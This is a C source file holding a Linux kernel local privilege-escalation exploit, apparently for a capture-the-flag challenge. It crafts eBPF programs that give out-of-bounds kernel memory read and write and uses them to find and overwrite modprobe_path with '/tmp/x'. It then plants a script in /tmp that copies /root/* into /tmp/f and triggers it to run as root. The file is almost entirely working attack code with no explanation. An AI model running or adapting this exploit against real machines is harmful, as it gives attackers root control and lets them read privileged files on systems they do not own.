#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int try_modprobe_at(int64_t off) {
    uint64_t v = arb_read(off);
    if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
        printf("Found /sbin @%ld (0x%lx) = %lx\n", off, (uint64_t)off, v);
        char *c = (char*)&v;
        if (c[5]=='/' && c[6]=='m') {
            printf(">>> modprobe HIT!\n");
            arb_write(off, 0x782f706d742fULL);
            uint64_t check = arb_read(off);
            printf("Verify: %lx\n", check);
            system("/tmp/p 2>/dev/null");
            sleep(1);
            puts("=== FLAG ===");
            system("cat /tmp/f 2>/dev/null");
            system("cat /root/* 2>/dev/null");
            return 1;
        }
    }
    return 0;
}

int main() {
    setbuf(stdout, NULL);
    puts("=== PWN v18 ===");

    mfd = map_c();
    if (mfd < 0) { puts("map fail"); return 1; }

    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    /* Use list_head at -136 for accurate physmap reference */
    uint64_t list_head = arb_read(-136);
    printf("list_head(-136)=%lx\n", list_head);

    /* Calculate physmap base - round to 1GB alignment */
    /* For 0xffff8908411060d9 & ~0x3FFFFFFF = 0xffff890840000000 */
    uint64_t physmap_base = list_head & ~0x3FFFFFFFULL;
    uint64_t list_phys = list_head - physmap_base;
    uint64_t value_phys = list_phys + 136;  /* Value is 136 bytes after list_head */
    printf("physmap_base=%lx value_phys=%lx (%ldMB)\n",
           physmap_base, value_phys, value_phys >> 20);

    /* modprobe_path at file offset 0x12be1e0, kernel usually at phys 0x1000000 */
    int64_t mp_phys = 0x1000000 + 0x12be1e0;  /* 0x22be1e0 ≈ 35.7MB */
    int64_t expected_off = mp_phys - (int64_t)value_phys;
    printf("mp_phys=0x%lx expected_off=%ld (%+ldMB)\n",
           (uint64_t)mp_phys, expected_off, expected_off >> 20);

    /* Phase 1: Search around expected offset ±8MB at 4KB steps */
    puts("Phase 1: ±8MB around expected...");
    for (int64_t delta = 0; delta < 0x800000; delta += 0x1000) {
        if (try_modprobe_at(expected_off + delta + 0x1e0)) return 0;
        if (delta > 0 && try_modprobe_at(expected_off - delta + 0x1e0)) return 0;
        if (delta % 0x200000 == 0 && delta > 0) printf("±%ldMB\n", delta >> 20);
    }

    /* Phase 2: Forward scan 0 to +64MB */
    puts("Phase 2: 0 to +64MB...");
    for (int64_t off = 0; off < 0x4000000; off += 0x2000) {
        if (try_modprobe_at(off + 0x1e0)) return 0;
        if (off % 0x800000 == 0 && off > 0) printf("+%ldMB\n", off >> 20);
    }

    /* Phase 3: Backward scan 0 to -64MB */
    puts("Phase 3: 0 to -64MB...");
    for (int64_t off = 0; off > -0x4000000; off -= 0x2000) {
        if (try_modprobe_at(off + 0x1e0)) return 0;
        if ((-off) % 0x800000 == 0 && off < 0) printf("-%ldMB\n", (-off) >> 20);
    }

    puts("Not found");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
